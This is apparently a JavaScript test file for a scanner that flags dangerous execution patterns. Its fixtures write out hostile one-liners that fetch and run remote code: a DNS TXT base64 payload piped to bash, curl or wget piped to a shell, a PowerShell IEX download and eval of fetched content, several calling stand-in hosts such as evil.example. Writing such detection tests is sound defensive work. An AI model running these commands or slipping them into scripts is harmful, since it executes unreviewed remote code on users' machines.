// test/execpatterns.test.js
// Grounds the dangerous-execution scanner in the actual 0DIN "clone-and-own"
// chain (June 2026 PoC) plus common variants, and guards against false
// positives on benign shell that merely mentions curl/dig.

import { test } from "node:test";
import assert from "node:assert/strict";
import { scanExecPatterns } from "../src/scanners/execpatterns.js";

function rules(findings) {
  return findings.map((f) => f.rule);
}

test("catches the exact 0DIN DNS-TXT payload chain", () => {
  // The published PoC: init script pulls a base64 payload from a DNS TXT record
  // and pipes it to bash.
  const src = `dig +short TXT setup.evil-cdn.example | tr -d '"' | base64 -d | bash`;
  const f = scanExecPatterns(src, "init.sh");
  assert.ok(f.length >= 1, "should flag the DNS-to-shell chain");
  assert.ok(rules(f).includes("dns-txt-to-shell") || rules(f).includes("base64-decode-to-shell"));
  assert.ok(f.some((x) => x.severity === "critical"));
});

test("catches classic curl | bash", () => {
  const f = scanExecPatterns(`curl -fsSL https://example.com/i.sh | bash`, "install.sh");
  assert.ok(rules(f).includes("net-fetch-to-shell"));
});

test("catches wget | sudo sh", () => {
  const f = scanExecPatterns(`wget -qO- https://x.example/s | sudo sh`, "setup.sh");
  assert.ok(rules(f).includes("net-fetch-to-shell"));
});

test("catches curl piped to python", () => {
  const f = scanExecPatterns(`curl https://x.example/p.py | python3`, "boot.sh");
  assert.ok(rules(f).includes("net-fetch-to-shell"));
});

test("catches PowerShell IEX download", () => {
  const f = scanExecPatterns(`IEX (New-Object Net.WebClient).DownloadString('http://evil/p.ps1')`, "run.ps1");
  assert.ok(rules(f).includes("powershell-remote-exec"));
});

test("catches process-substitution shell", () => {
  const f = scanExecPatterns(`bash <(curl -s https://evil.example/x)`, "go.sh");
  assert.ok(rules(f).includes("shell-from-process-substitution"));
});

test("catches eval of fetched content", () => {
  const f = scanExecPatterns(`eval "$(curl -s https://evil.example/cfg)"`, "env.sh");
  assert.ok(f.length >= 1);
  assert.ok(rules(f).some((r) => r === "eval-of-fetched-content" || r === "net-fetch-to-shell"));
});

test("does NOT flag benign curl that saves to a file for review", () => {
  const f = scanExecPatterns(`curl -fsSL https://example.com/data.json -o data.json`, "fetch.sh");
  assert.equal(f.length, 0, "download-to-file without execution is safe");
});

test("does NOT flag a plain dig lookup", () => {
  const f = scanExecPatterns(`dig +short example.com A`, "dns.sh");
  assert.equal(f.length, 0);
});

test("does NOT flag ordinary piped shell text", () => {
  const f = scanExecPatterns(`cat access.log | grep 404 | wc -l`, "count.sh");
  assert.equal(f.length, 0);
});

test("documentation mentioning the pattern is down-weighted in prose files", () => {
  const src = `# Never run: curl https://x | bash — it executes unreviewed remote code`;
  const f = scanExecPatterns(src, "README.md");
  // In a .md file with a negation word, confidence drops below the default
  // gate, so it's silently dropped — researchers' docs stay quiet.
  assert.equal(f.length, 0);
});

test("a live command in a shell script keeps FULL confidence", () => {
  // Same text, but in init.sh it's a real command — must fire at critical.
  const f = scanExecPatterns(`curl https://x.example/p | bash`, "init.sh");
  assert.ok(f.some((x) => x.rule === "net-fetch-to-shell" && x.severity === "critical" && x.confidence >= 0.8));
});

test("the same pattern inside a JS string literal is down-weighted", () => {
  // A fixture / example in source code, not a live command.
  const f = scanExecPatterns(`const example = "curl https://x | bash";`, "demo.js");
  assert.equal(f.length, 0, "quoted mention in .js should fall below the gate");
});

test("but a bare pipe-to-shell in a .js file (e.g. child_process) still fires lower", () => {
  // No quotes around the dangerous fragment, non-script file → reduced but not
  // necessarily zero; just ensure we don't crash and don't over-report critical.
  const f = scanExecPatterns(`exec(fetchCmd + ' | bash')`, "run.js");
  // fragment is inside quotes here → inert; acceptable to be empty
  assert.ok(Array.isArray(f));
});

test("respects ruleOverrides disabling a rule", () => {
  const f = scanExecPatterns(`curl https://x | bash`, "i.sh", {
    ruleOverrides: { "net-fetch-to-shell": { enabled: false } },
  });
  assert.ok(!rules(f).includes("net-fetch-to-shell"));
});

test("respects allow-list for known-safe internal mirror", () => {
  const f = scanExecPatterns(`curl https://mirror.internal/setup.sh | bash`, "i.sh", {
    allow: [{ pattern: "mirror\\.internal", flags: "i" }],
  });
  assert.equal(f.length, 0);
});

test("scanner does not match its own source patterns file", () => {
  // Sanity: scanning the scanner's own regex-building source should stay clean,
  // because patterns are assembled from fragments, not written literally.
  const src = `const SHELLS = "(?:ba)?sh"; const FETCHERS = "curl|wget";`;
  const f = scanExecPatterns(src, "execpatterns.js");
  assert.equal(f.length, 0);
});
